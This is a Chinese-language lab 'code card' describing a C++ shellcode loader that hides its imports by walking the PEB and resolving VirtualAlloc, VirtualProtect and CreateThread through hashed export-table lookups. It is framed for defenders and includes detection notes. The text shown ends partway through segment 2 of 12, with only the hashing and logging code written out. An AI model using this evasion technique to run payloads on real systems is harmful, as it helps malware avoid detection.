# PE 导入隐藏与 API 哈希解析加载器（R-C2X-183）
语言/运行时：C++17（MSVC x64；仅当前进程） ｜ 平台与架构：Windows 10/11 x64 ｜ 依赖与版本：Windows SDK 10.0.22621、`kernel32.lib`、MSVC 19.3x（VS 2022 x64 工具集） ｜ 前提与权限：仅已授权隔离靶场中的当前进程与自备测试载荷，普通用户权限即可、无需管理员；链接期不导入 `GetProcAddress`/`VirtualAlloc`/`VirtualProtect`/`CreateThread` ｜ 动作：`编译期 constexpr 计算 djb2/ROR13/FNV-1a 目标哈希 → PEB → Ldr → InMemoryOrderModuleList 遍历（或 GetModuleHandleW，Ldr 未初始化回退 LoadLibraryExW(..., DONT_RESOLVE_DLL_REFERENCES)）→ 读 IMAGE_EXPORT_DIRECTORY 三张表按哈希/序号定位并二次解析转发导出 → 依次解析 VirtualAlloc、VirtualProtect、CreateThread（另解析 VirtualFree 供清理）→ RW 写入自备测试载荷、改 RX、创建线程执行并回收` ｜ 占位符：`<SHELLCODE_FILE>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡对应 R-C2X-183，给出一份可拼接为单文件 `API哈希解析加载器.cpp` 的 C++17 教学实现，面向防守方与授权测试人员在**隔离靶场、当前进程**内观察「PE 导入表精简 + 导出表哈希遍历 + 自备 shellcode 内存执行」的组成、运行条件与遥测痕迹。核心演示链路与清单一致：编译期用 `constexpr` 预计算目标导出名哈希（`djb2`：`h = h * 33 + c`；`ROR13`：`h = ((h >> 13) | (h << 19)) + c`；或 32 位 `fnv1a`），运行期从 `PEB → Ldr → InMemoryOrderModuleList` 遍历已加载模块（也可选 `GetModuleHandleW` 路径），读取模块导出目录的 `AddressOfNames`、`AddressOfNameOrdinals`、`AddressOfFunctions` 三张表，逐名字算哈希与常量比对，命中后由序号索引 `AddressOfFunctions` 取函数 RVA，再依次解析 `VirtualAlloc`、`VirtualProtect`、`CreateThread` 加载自备载荷。

本卡不附带任何真实恶意 shellcode、第三方凭据、密钥、公网地址或域名。示例载荷路径默认 `./payload/shellcode.bin`（D02 `<SHELLCODE_FILE>`），由使用者在隔离虚拟机内自行放置**自备的无害测试桩**；最简返回桩只需一个字节 `0xC3`（`ret`，正常返回当前线程包装器），也可使用自己编写并审计过的位置无关代码。程序仅在当前进程分配内存、写载荷、把页从 `PAGE_READWRITE` 改为 `PAGE_EXECUTE_READ`（RX，避免常驻 RWX）并以 `CreateThread` 启动线程；不做跨进程注入、不修改第三方软件、不写注册表、不设持久化、不访问网络。链接期只保留 `LoadLibraryExW`（清单指定的 Ldr 回退路径）与 CRT/只读文件/日志辅助函数等普通导入，绝不直接调用或静态链接 `GetProcAddress`、`VirtualAlloc`、`VirtualProtect`、`CreateThread`。

配置注入、JSON Lines 日志、退出码与短码按 [公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02），卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」，注释与文风按 [写作规范](../../../../../项目文档/写作规范.md)。机制参考库内 [PE 机制与源码拆解](../../../../检测响应/内存与执行环境/PE格式与加载器/机制与源码拆解.md) 第 1、2.2、6 节、[PE 检测映射](../../../../检测响应/内存与执行环境/PE格式与加载器/检测映射.md) 第 1、4.2 节、[CTF Wiki：导出表](../../../../二进制/可执行文件/CTF-Wiki/PE/导出表.md)、[导入表](../../../../二进制/可执行文件/CTF-Wiki/PE/导入表.md) 与已归档上游源码（见文末来源）。本卡仅做**静态撰写与文档核对**，未在编写环境编译、运行或采集 EDR/Sysmon 事件，证据状态为 `文档核对`，不写成 `靶场实测`。

### 调用链关键约定与易错点

1. **三套哈希的参数与字节口径必须一致**。`djb2` 初值 `5381`、每字节 `h = h * 33u + c`；`ROR13` 初值 `0`、每字节先右旋 13 位（`(h >> 13) | (h << 19)`）再加 `c`；本卡 `fnv1a` 明确采用 **32 位** FNV-1a（初值 `0x811C9DC5`、质数 `16777619`，先异或后乘），不是 64 位版本。三种算法都在 `uint32_t` 上按模 `2^32` 回绕运算，不依赖有符号溢出。导出名按 **ASCII 原大小写**计算到 `\0` 前（不含 NUL 字节），因为 Windows 导出名字符串区分大小写；模块名（如 `kernel32.dll`）做 ASCII 小写折叠后哈希以忽略 `KERNEL32.DLL` 大小写差异。目标常量 `kHashVirtualAlloc` 等在编译期由所选 `CSKF_HASH_ALGO`（`0`=djb2、`1`=ROR13、`2`=FNV-1a，默认 `0`）算出；若换算法编译，二进制里只会嵌入该算法对应的一组常量，不会同时出现三套常量。`--print-hashes` 可在运行时一次性打印三种算法的目标十六进制值，供防守方做静态特征比对。

2. **PEB 链表布局与 `Ldr` 生命周期**。x64 Windows 10/11 中 `gs:[0x60]` 指向 `PEB`（用 `__readgsqword(0x60)` 或 `NtCurrentTeb()->ProcessEnvironmentBlock` 均可）；`PEB_LDR_DATA.InMemoryOrderModuleList` 的链表节点是 `LDR_DATA_TABLE_ENTRY.InMemoryOrderLinks`（不是结构体首地址），须用 `CONTAINING_RECORD` 回推条目起点。本卡自定义 `LabLdrEntry` 只声明到 `BaseDllName`（x64 偏移：`InLoadOrderLinks` `0x00`、`InMemoryOrderLinks` `0x10`、`InInitializationOrderLinks` `0x20`、`DllBase` `0x30`、`EntryPoint` `0x38`、`SizeOfImage` `0x40`、`FullDllName` `0x48`、`BaseDllName` `0x58`），避免依赖 `<winternl.h>` 中不完整的 `LDR_DATA_TABLE_ENTRY`。遍历上限 1024 项防止循环链表损坏导致死循环。**易错点**：① 普通 EXE 的 `main` 由系统加载器启动，`Ldr` 早已初始化；`Ldr == nullptr` 主要出现在手工映射或极早期自定义加载上下文。② 不加 loader lock 直接读链表，在并发 `LoadLibrary`/`FreeLibrary` 的程序里有竞争风险；本卡只在单线程启动解析阶段遍历一次。③ 自定义结构体偏移是 x64 Windows 10/11 口径，换架构或未来结构变化需重核对。

3. **模块定位三级路径与 `LoadLibraryExW` 标志差异**。默认 `--module-mode auto`：先走 PEB 哈希匹配；未命中再试 `GetModuleHandleW(L"kernel32.dll")`（或目标模块名）；仍失败（例如 `Ldr` 未初始化且 GMH 亦不可用）才调用静态导入的 `LoadLibraryExW(module, nullptr, DONT_RESOLVE_DLL_REFERENCES)`，并记 `module.fallback`。`--module-mode peb` 跳过 GMH，`--module-mode gmh` 先走 GMH。注意 `DONT_RESOLVE_DLL_REFERENCES`（`0x1`）的语义：若模块原本未加载，它只映射映像、不解析其导入也不调用 `DllMain`，因此只适合在清单要求的 `Ldr` 未初始化兜底场景里**读导出表**；而转发导出指向尚未加载的目标 DLL 时，本卡用 `LoadLibraryExW(name, nullptr, 0)` 正常加载，保证目标依赖与初始化完成，不能拿 `DONT_RESOLVE_DLL_REFERENCES` 去执行未初始化 DLL 的函数。

4. **三张导出表的索引关系与边界**。`IMAGE_EXPORT_DIRECTORY` 里 `AddressOfNames`（`DWORD` 名称 RVA 数组）与 `AddressOfNameOrdinals`（`WORD` 索引数组）长度均为 `NumberOfNames`；命中 `names[i]` 后，真正索引 `AddressOfFunctions`（EAT，`DWORD` 函数 RVA 数组，长度 `NumberOfFunctions`）的是 `ordinals[i]`，**不是循环下标 `i`**，最终导出序号是 `Base + ordinals[i]`。`NumberOfNames == 0` 表示只有按序号导出的函数，这类名字不在 `AddressOfNames` 中，只能走 `ordinal - Base` 索引 EAT（本卡保留 `lookupByOrdinal` 与合成自检）。程序验证 `MZ`/`PE\0\0` 签名、`OptionalHeader.Magic == IMAGE_NT_OPTIONAL_HDR64_MAGIC`、`SizeOfImage` 与三张表的 `rva + count * elemSize` 不越出映像，并用有上限的 NUL 查找（单个名字 ≤512 字节）防越界读。**易错点**：内存中模块基址加 RVA 能直接寻址，是因为 Windows 加载器已按节 RVA 映射 `MEM_IMAGE`；若把**磁盘文件字节**原样读进堆缓冲区，文件偏移（PointerToRawData）不等于内存 RVA，不能直接套这套算法（本卡只解析已映射模块）。

5. **转发导出（Forwarder RVA）二次解析**。当取得的 `funcRva` 落在导出目录区间 `[DataDirectory[0].VirtualAddress, +Size)` 内时，它不是代码地址，而是指向形如 `"KERNELBASE.VirtualAlloc"`、`"NTDLL.Rtl..."` 或 `"USER32.#123"`（模块名+导出函数名，或模块名+`#序号`）的 ASCII 字符串；直接把 `base + funcRva` 当函数调用会跳进字符串导致崩溃。本卡先解析出目标模块与目标名（或 `#ordinal`），在已加载模块中找目标模块，未加载则用 `LoadLibraryExW(..., 0)` 正常加载，再递归按名哈希或序号解析；递归深度上限 8 层防转发环。模块名部分限制为 `[A-Za-z0-9._-]` 且不含 `..`、长度 ≤64，防损坏导出表把模块名伪造成任意磁盘路径。

6. **只解析前向 API 指针不等于消除所有观测面**。链接期不导入 `GetProcAddress`/`VirtualAlloc` 只是让静态导入表（`DataDirectory[1]`、INT/IAT）里看不到这些敏感名称。编译后的 EXE 仍会因 CRT、`CreateFileW`/`ReadFile`、`GetModuleHandleW`、`LoadLibraryExW` 等出现普通 `kernel32.dll`（或 API Set）导入项，所以「导入表只剩一个 `LoadLibraryA`」属于更激进的无 CRT/`NODEFAULTLIB` 变体，不是本卡完整 C++ 程序的表现。本卡在 `--selftest` 与正式运行前主动审计**本进程导入表**（`auditOwnImports`），确认没有 `GetProcAddress`/`VirtualAlloc`/`VirtualProtect`/`CreateThread`，并用 `VirtualQuery` 记录解析出的函数地址是否落在已提交的 `MEM_IMAGE` 映像内（若 EAT 被改成指向私有内存跳板的钩子，`image_backed` 会变为 `0`，便于教学对比）。

7. **载荷 ABI、线程等待与回滚边界**。`CreateThread` 的入口按 `LPTHREAD_START_ROUTINE`（`DWORD WINAPI(LPVOID)`）调用；自备测试 shellcode 必须遵循 Microsoft x64 调用约定、保持栈 16 字节对齐语义并自行 `ret` 返回，不能假设有 CRT 初始化或返回后还有栈帧可用。内存先以 `PAGE_READWRITE` 分配并 `memcpy`，再用哈希解析出的 `VirtualProtect` 改为 `PAGE_EXECUTE_READ`，调 `FlushInstructionCache` 后建线程，超时默认 10000 ms（`--timeout-ms` 1–300000）。线程正常结束后才用同样哈希解析的 `VirtualFree`（额外第 4 个解析项，仅用于清理）`MEM_RELEASE` 释放整区；若超时或等待失败，**不**在线程仍可能执行时 `VirtualFree`，也不调用 `TerminateThread` 强杀，而是保留页并返回退出码 2，由本进程退出统一回收。清单里的 `<SHELLCODE_BIN>` 指自备原始字节文件，按 D02 固定占位符表统一落名为 `<SHELLCODE_FILE>`。

## 配置、占位符与日志

本卡只使用下列 D02 第 2 节已有占位符，不新增 D02 占位符，也不使用 `<TARGET_PID>`（只操作当前进程）：

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途与约束 |
| --- | --- | --- | --- | --- | --- | --- |
| `<SHELLCODE_FILE>` | path，默认 `./payload/shellcode.bin`；原始字节文件，1 B–16 MiB；长度 ≤260，不含 `..` 路径段 | `shellcode_file` | `CSKF_SHELLCODE_FILE` | `CSKF_SHELLCODE_FILE_DEFAULT` | `--shellcode-file` | 仅自备测试 shellcode 的本地路径；`--selftest`、`--resolve-only`、`--print-hashes` 不读取它。对应清单中的 `<SHELLCODE_BIN>` 输入概念 |
| `<CONFIG_FILE>` | path，默认 `./cskf.json`；`--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB、UTF-8 无 BOM、顶层为对象、拒绝重复键与尾随内容 |
| `<LOG_LEVEL>` | enum，默认 `INFO`；取值 `DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | `stderr` JSON Lines 过滤阈值，低于该级别不写 |

本卡自有命令行选项（不占用 D02 占位符）：`--selftest`（只读自检：哈希交叉核对、合成导出/转发/无名字序号表测试、PEB/GMH 模块查找、IAT 审计与真实 kernel32 导出哈希解析；不读载荷、不分配可执行内存、不创建线程）、`--resolve-only`（只做 IAT 审计与 API 动态解析，不读载荷或分配内存）、`--print-hashes`（向 `stdout` 打印三种哈希算法的目标常量十六进制值后退出 0）、`--module-mode <auto|peb|gmh>`（模块定位策略，默认 `auto`）、`--timeout-ms <ms>`（线程等待超时，1–300000，默认 10000）、`--help`。编译期宏 `CSKF_HASH_ALGO` 取 `0`（djb2，默认）、`1`（ROR13）、`2`（FNV-1a），变更后需重编使 `constexpr` 常量与运行期哈希同步切换。

合并顺序严格为「命令行 > `CSKF_*` 环境变量（非空才生效）> JSON 字段 > 编译期默认宏」。默认 `./cskf.json` 不存在时跳过 JSON 层并记 WARN；显式 `--config` 或 `CSKF_CONFIG` 指向的文件不存在、是目录退出 1（`E_ARG`），读取权限被拒退出 4（`E_PERM`）。JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、空文件或超 1 MiB 退出 3（`E_JSON`）；`log_level` 或 `shellcode_file` 的 JSON 值类型非字符串退出 3（`E_VERIFY`）；最终 `log_level` 非枚举、`shellcode_file` 为空/超 260 字符/含控制字符/含 `..` 段退出 1（`E_ARG`）；未知 JSON 字段忽略并各记一条 WARN（只记字段名、不记值）。

隔离靶场 `cskf.json` 示例（只含本卡读取的字段，合法 JSON，可用 `jq -e . cskf.json` 校验）：

```json
{
  "log_level": "INFO",
  "shellcode_file": "./payload/shellcode.bin"
}
```

条件：仅在隔离靶场临时目录使用；不含令牌、凭据、真实主机信息，实验结束后删除，不提交入库。JSON 不支持注释与尾随逗号；若把测试载荷放到其他自建子目录，可用 `--shellcode-file` 或 `CSKF_SHELLCODE_FILE` 临时覆盖而无需改文件。
检测/噪声：读取配置只产生本地文件打开/读取行为，不分配可执行内存、不建线程；`config.loaded` 只记日志级别、模块模式与是否加载了 JSON，不打印配置全文或载荷内容；未知字段 WARN 不含字段值。

`stderr` 日志按 D02 第 4 节输出 UTF-8 无 BOM 的 JSON Lines，每行一个对象，不新增扩展字段：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `apihashloader`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ≤256 字节并转义），可选 `err`、`bytes`、`duration_ms`（不适用时省略，不写 `null`）。事件名：`config.loaded`、`config.unknown_field`、`config.default_missing`、`module.found`、`module.fallback`、`export.forward`（DEBUG）、`iat.checked`、`api.resolve`、`selftest.begin`、`selftest.ok`、`resolve.ok`、`payload.read`、`memory.allocated`、`memory.protect_rx`、`thread.created`、`thread.exited`、`memory.freed`、`thread.timeout`、`fatal`。日志不打印绝对函数地址、完整载荷字节或密钥，只记名称、计数、保护常量与长度。

虚构的成功流程日志示例（时间戳与扫描计数为示意值，非实测输出）：

```jsonl
{"ts":"2026-12-23T08:00:00.123Z","level":"INFO","component":"apihashloader","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: log_level=INFO module_mode=auto json_loaded=1"}
{"ts":"2026-12-23T08:00:00.125Z","level":"INFO","component":"apihashloader","event":"iat.checked","session_id":"","task_id":"","rc":0,"msg":"own IAT checked: modules=3 named=32 sensitive=0"}
{"ts":"2026-12-23T08:00:00.127Z","level":"INFO","component":"apihashloader","event":"module.found","session_id":"","task_id":"","rc":0,"msg":"module kernel32.dll located via PEB InMemoryOrderModuleList"}
{"ts":"2026-12-23T08:00:00.130Z","level":"INFO","component":"apihashloader","event":"api.resolve","session_id":"","task_id":"","rc":0,"msg":"resolved VirtualAlloc via hashed EAT; names_scanned=642 image_backed=1"}
{"ts":"2026-12-23T08:00:00.131Z","level":"INFO","component":"apihashloader","event":"api.resolve","session_id":"","task_id":"","rc":0,"msg":"resolved VirtualProtect via hashed EAT; names_scanned=711 image_backed=1"}
{"ts":"2026-12-23T08:00:00.132Z","level":"INFO","component":"apihashloader","event":"api.resolve","session_id":"","task_id":"","rc":0,"msg":"resolved CreateThread via hashed EAT; names_scanned=655 image_backed=1"}
{"ts":"2026-12-23T08:00:00.140Z","level":"INFO","component":"apihashloader","event":"memory.protect_rx","session_id":"","task_id":"","rc":0,"msg":"payload page protection RW->RX completed"}
{"ts":"2026-12-23T08:00:00.151Z","level":"INFO","component":"apihashloader","event":"thread.exited","session_id":"","task_id":"","rc":0,"msg":"payload thread exited; thread_exit_code=0"}
{"ts":"2026-12-23T08:00:00.152Z","level":"INFO","component":"apihashloader","event":"memory.freed","session_id":"","task_id":"","rc":0,"msg":"VirtualAlloc region released via resolved VirtualFree","bytes":1}
```

条件：仅在已授权隔离靶场运行；`stderr` 可由调用方重定向到仅当前用户可读写的临时文件（如 `2> run.jsonl`），用 `jq -c . run.jsonl` 校验每行合法性，用完删除且不提交。`export.forward` 与 `module.fallback` 属常规观测，示例未触发时不出现。
检测/噪声：以上是**程序自产日志**，不是 EDR、ETW 或 Sysmon 遥测，攻击实现也可删除或伪造；防守判定必须以系统侧事件、内存页属性与调用栈遥测为主，自产 JSONL 只作实验步骤对齐辅助。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`、`--print-hashes`；`--selftest` 全部断言通过；`--resolve-only` 解析成功；正式模式载荷线程在超时前退出且清理完成（线程自身退出码只写入 `thread.exited` 的 `msg`，不改变加载器 0 退出码） |
| 1 | `E_ARG` / `E_NOT_FOUND` | 未知/缺值参数；`log_level`/`module-mode`/`timeout-ms` 越界；`shellcode_file` 路径为空、超 260 字符或含 `..` 段；显式配置文件不存在或是目录；kernel32 模块或目标导出哈希未找到（`E_NOT_FOUND`）；自备载荷文件不存在（`E_NOT_FOUND`） |
| 2 | `E_INTERNAL` / `E_TIMEOUT` | 配置或载荷文件非权限类打开/读取失败；`VirtualAlloc`、`VirtualProtect`、`CreateThread` 非权限类失败；载荷线程等待超时或 `WAIT_FAILED`（`E_TIMEOUT`）；未预期的标准/未知异常兜底 |
| 3 | `E_JSON` / `E_VERIFY` | JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、空文件、超 1 MiB（`E_JSON`）；`log_level`/`shellcode_file` JSON 类型非字符串；载荷大小为 0 或超 16 MiB、读取时文件缩短；PE 头/导出表/数组 RVA 越界、转发字符串非法或超 8 层；本进程 IAT 检出四个敏感导入之一；自检断言失败（`E_VERIFY`） |
| 4 | `E_PERM` | 配置或载荷文件读取 `ERROR_ACCESS_DENIED`；`VirtualAlloc`/`VirtualProtect`/`CreateThread` 返回失败且 `GetLastError()` 为 `ERROR_ACCESS_DENIED` 或 `ERROR_NOACCESS` |

构建：`cl /nologo /std:c++17 /EHsc /MT /O2 /W3 /utf-8 /D_CRT_SECURE_NO_WARNINGS /DCSKF_HASH_ALGO=0 API哈希解析加载器.cpp kernel32.lib`（MSVC 19.3x 及以上、VS 2022 x64 Native Tools Command Prompt、Windows SDK 10.0.22621；输出 `API哈希解析加载器.exe`，编译产物不提交；可改 `/DCSKF_HASH_ALGO=1` 或 `2` 分别重编 ROR13、FNV-1a 版本，用 `dumpbin /imports` 复核 IAT 不变）。

校验：`API哈希解析加载器.exe --selftest`（期望退出码 0 且 `stdout` 末行以 `selftest ok` 开头；自检不读 `./payload/shellcode.bin`、不分配可执行页、不建线程；另用 `dumpbin /imports API哈希解析加载器.exe` 确认无 `GetProcAddress`、`VirtualAlloc`、`VirtualProtect`、`CreateThread`，有 `cskf.json` 时用 `jq -e . cskf.json` 校验）。

## 代码单元

源码按职责分为 12 段，每段依次为解析、一个代码块（块首一句「`API哈希解析加载器.cpp` 第 n/12 段」标注注释）与紧邻的 `条件：`、`检测/噪声：` 两行。各段按顺序拼合即得完整单文件 `API哈希解析加载器.cpp`（UTF-8 无 BOM；块首段标注是合法 C++ 行注释，保留或删去均可编译）。所有函数与结构均在匿名命名空间内定义（`main` 除外），不引用自定义头文件，不链接 `ntdll.lib`。

### 1. 头文件、编译期三算法哈希、目标常量与函数指针类型

本段定义平台宏、引入系统头文件并开启匿名命名空间，给出 `djb2`、`ROR13`、32 位 `fnv1a` 的 `constexpr` 实现与模块名小写折叠哈希，按 `CSKF_HASH_ALGO` 计算四个 API 和 `kernel32.dll` 的编译期哈希常量，并声明四个函数的指针类型与 `ApiSet` 容器。`static_assert` 与预处理检查把程序限制在 x64 且哈希算法编号在 0–2 内；所有 `hash*` 函数既可编译期求值也可运行期调用，保证两侧算法完全一致。

```cpp
// API哈希解析加载器.cpp 第 1/12 段：头文件、constexpr 三算法哈希与函数指针类型
// 仅用于已授权隔离靶场的当前进程教学；不静态链接 GetProcAddress/VirtualAlloc/VirtualProtect/CreateThread。
#define _CRT_SECURE_NO_WARNINGS
#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00  // Windows 10：对齐本卡验证平台
#endif
#include <windows.h>
#include <winternl.h>        // PEB、PEB_LDR_DATA（InMemoryOrderModuleList）
#include <intrin.h>          // __readgsqword：读取 x64 gs:[0x60] 的 PEB 指针
#include <algorithm>
#include <chrono>
#include <cstddef>
#include <cstdint>
#include <ctime>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <exception>
#include <string>
#include <utility>
#include <vector>
#ifndef _WIN64
#error "R-C2X-183 requires MSVC x64 (_WIN64)"
#endif
namespace {
// HashAlgo 选择编译期哈希算法；数值直接对应 CSKF_HASH_ALGO 宏取值。
enum class HashAlgo : int { Djb2 = 0, Ror13 = 1, Fnv1a = 2 };
#ifndef CSKF_HASH_ALGO
#define CSKF_HASH_ALGO 0  // 默认 djb2；命令行可传 1=ROR13、2=FNV-1a
#endif
static_assert(CSKF_HASH_ALGO >= 0 && CSKF_HASH_ALGO <= 2, "CSKF_HASH_ALGO must be 0, 1 or 2");
static_assert(sizeof(void*) == 8, "pointer size must be 8 bytes");
// hashSeed：三种算法的初始累加器；输入算法枚举，返回无符号 32 位种子，无失败分支。
constexpr uint32_t hashSeed(HashAlgo a) {
    if (a == HashAlgo::Djb2) return 5381u;
    if (a == HashAlgo::Ror13) return 0u;
    return 0x811C9DC5u;  // 32 位 FNV-1a 偏移基值
}
// hashAppend：向哈希状态 h 混入一个字节 c；模 2^32 无符号回绕是定义良好的行为。
constexpr uint32_t hashAppend(uint32_t h, uint8_t c, HashAlgo a) {
    if (a == HashAlgo::Djb2) return h * 33u + c;  // h = h * 33 + c
    if (a == HashAlgo::Ror13) return ((h >> 13) | (h << 19)) + c;  // ROR13 后加字节
    return (h ^ c) * 16777619u;  // 32 位 FNV-1a：先异或再乘质数
}
// lowerAscii：把 ASCII 大写字母转小写，供模块名大小写无关匹配；其余字节原样保留。
constexpr uint8_t lowerAscii(uint8_t c) {
    return (c >= 'A' && c <= 'Z') ? static_cast<uint8_t>(c - 'A' + 'a') : c;
}
// hashAnsiN：对已知长度 n 的字节序列求哈希；导出名与模块名哈希共用该步进函数。
constexpr uint32_t hashAnsiN(const char* s, size_t n, HashAlgo a) {
    uint32_t h = hashSeed(a);
    for (size_t i = 0; i < n; ++i) h = hashAppend(h, static_cast<uint8_t>(s[i]), a);
    return h;
}
// hashAscii：对 NUL 结尾字面量按所选算法求哈希，编译期常量初始化直接调用。
constexpr uint32_t hashAscii(const char* s, HashAlgo a = static_cast<HashAlgo>(CSKF_HASH_ALGO)) {
    size_t n = 0; while (s[n]) ++n;
    return hashAnsiN(s, n, a);
}
// hashModuleAscii：模块名忽略大小写版本，先逐字节小写折叠再混入哈希。
constexpr uint32_t hashModuleAscii(const char* s, HashAlgo a = static_cast<HashAlgo>(CSKF_HASH_ALGO)) {
    uint32_t h = hashSeed(a);
    for (size_t i = 0; s[i]; ++i) h = hashAppend(h, lowerAscii(static_cast<uint8_t>(s[i])), a);
    return h;
}
// 编译期目标常量：二进制中只保留 kHashAlgo 对应的一组哈希，而不是明文 API 名称（IAT 中也没有）。
constexpr HashAlgo kHashAlgo = static_cast<HashAlgo>(CSKF_HASH_ALGO);
constexpr uint32_t kHashVirtualAlloc = hashAscii("VirtualAlloc");
constexpr uint32_t kHashVirtualProtect = hashAscii("VirtualProtect");
constexpr uint32_t kHashCreateThread = hashAscii("CreateThread");
constexpr uint32_t kHashVirtualFree = hashAscii("VirtualFree");  // 仅用于释放自有分配
constexpr uint32_t kHashKernel32 = hashModuleAscii("kernel32.dll");
constexpr uint32_t kHashNtdll = hashModuleAscii("ntdll.dll");
// 边界常量：配置上限 1 MiB、载荷上限 16 MiB（D02），链表与导出表防死循环/异常计数上限。
constexpr uint32_t kMaxConfigBytes = 1048576, kMaxPayloadBytes = 16777216;
constexpr int kMaxForwardDepth = 8, kMaxModules = 1024, kMaxImportMods = 1024;
constexpr DWORD kMaxExportEntries = 1048576;
// 四个 API 的原型对应 kernel32 导出签名；调用经函数指针，不产生静态导入符号引用。
using FnVirtualAlloc = LPVOID (WINAPI*)(LPVOID, SIZE_T, DWORD, DWORD);
using FnVirtualProtect = BOOL (WINAPI*)(LPVOID, SIZE_T, DWORD, PDWORD);
using FnCreateThread = HANDLE (WINAPI*)(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
using FnVirtualFree = BOOL (WINAPI*)(LPVOID, SIZE_T, DWORD);
// ApiSet 保存运行时解析出的入口；free 仅负责回收本进程刚分配的载荷页。
struct ApiSet {
    FnVirtualAlloc alloc = nullptr;
    FnVirtualProtect protect = nullptr;
    FnCreateThread createThread = nullptr;
    FnVirtualFree free = nullptr;
};
```
条件：见卡头前提；须用 MSVC x64 工具集（`_WIN64` 已定义）与 Windows SDK 10.0.22621 编译，`CSKF_HASH_ALGO` 只能是 `0`、`1` 或 `2`；源文件以 UTF-8 无 BOM 保存并配合 `/utf-8`。
检测/噪声：纯编译期常量与类型声明，无独立运行行为；磁盘上的 EXE 不含 `VirtualAlloc` 等目标 API 的明文导入名，但含编译期哈希后的 32 位常量（静态 YARA 可匹配小端字节序列），且编译期字符串字面量若未被优化器消除仍可能出现在 `.rdata`（本卡不额外混淆字面量）。

### 2. 受控错误、D02 JSON Lines 日志、UTF-8 与字符串辅助

本段定义携带 D02 退出码与 `E_*` 短码的 `CardError` 异常、日志阈值与导出扫描计数全局量，以及级别解析、JSON 转义、UTC 毫秒时间戳、`emitLog`（固定 D02 字段，可选 `err`/`bytes`/`duration_ms` 按需输出）、RFC 3629 UTF-8 校验、UTF-8 转 UTF-16 和 32 位十六进制格式化辅助。日志写入 `stderr`，失败不影响程序退出码，消息统一限长并转义控制字符。

```cpp
// API哈希解析加载器.cpp 第 2/12 段：受控错误、JSON Lines 日志与 UTF-8/字符串辅助
// CardError 携带 D02 第 5 节退出码 code、错误短码 shortCode 与简短原因 detail，供 main 统一记 fatal。
struct CardError : std::exception {
    int code;
    const char* shortCode;
    std::string detail;
    CardError(int c, const char* sc, std::string d) : code(c), shortCode(sc), detail(std::move(d)) {}
};
int g_logThreshold = 1;         // 0=DEBUG, 1=INFO, 2=WARN, 3=ERROR；默认 INFO
uint64_t g_namesHashed = 0;     // 导出表哈希比对总次数，用于日志与遥测对照（只计数不存名字）
// levelOf：解析 D02 日志级别名；非法字符串返回 -1，由调用方归 E_ARG。
int levelOf(const std::string& s) {
    if (s == "DEBUG") return 0;
    if (s == "INFO") return 1;
    if (s == "WARN") return 2;
    if (s == "ERROR") return 3;
    return -1;
}
// jsonEscape：按 RFC 8259 转义引号、反斜杠与 C0 控制字符，返回不含外层引号的字符串片段。
std::string jsonEscape(const std::string& s) {
    std::string out;
    for (unsigned char c : s) {
        if (c == '"' || c == '\\') { out += '\\'; out += static_cast<char>(c); }
        else if (c >= 0x20) out += static_cast<char>(c);
        else { char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", static_cast<unsigned int>(c)); out += b; }
    }
    return out;
}
// utcNow：生成 YYYY-MM-DDTHH:MM:SS.mmmZ 的 UTC 时间戳，固定带 Z，不用本地时区。
std::string utcNow() {
    auto ms = std::chrono::duration_cast<std::chrono::milliseconds>(
        std::chrono::system_clock::now().time_since_epoch()).count();
    std::time_t sec = static_cast<std::time_t>(ms / 1000);
    std::tm utc{};
    if (gmtime_s(&utc, &sec) != 0) return "1970-01-01T00:00:00.000Z";  // 时钟转换兜底
    char b[40];
    std::snprintf(b, sizeof(b), "%04d-%02d-%02dT%02d:%02d:%02d.%03lldZ",
                  utc.tm_year + 1900, utc.tm_mon + 1, utc.tm_mday,
                  utc.tm_hour, utc.tm_min, utc.tm_sec, static_cast<long long>(ms % 1000));
    return b;
}
// winErr：把 Win32 错误码转成十进制短句，不调用 FormatMessage 以避免本地化换行文本。
std::string winErr(DWORD e) {
    return "Win32 error " + std::to_string(static_cast<unsigned long>(e));
}
// emitLog：按 D02 4.1 向 stderr 写一条 JSON Lines；低于 g_logThreshold 直接丢弃，写失败忽略。
void emitLog(int lvl, const char* levelName, const char* event, int rc,
             const std::string& msg, const char* err = nullptr, long long bytes = -1) {
    if (lvl < g_logThreshold) return;
    std::string line = "{\"ts\":\"" + utcNow() + "\",\"level\":\"" + levelName +
        "\",\"component\":\"apihashloader\",\"event\":\"" + event +
        "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
        ",\"msg\":\"" + jsonEscape(msg.substr(0, 256)) + "\"";
    if (err) line += ",\"err\":\"" + jsonEscape(std::string(err).substr(0, 256)) + "\"";
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);
    line += "}";
    std::fprintf(stderr, "%s\n", line.c_str());
    std::fflush(stderr);
}
// validUtf8：按 RFC 3629 校验 UTF-8，拒绝截断、坏续字节、过长编码、越界码点与代理区。
bool validUtf8(const std::string& s) {
    size_t i = 0;
    while (i < s.size()) {
        unsigned char c = static_cast<unsigned char>(s[i]);
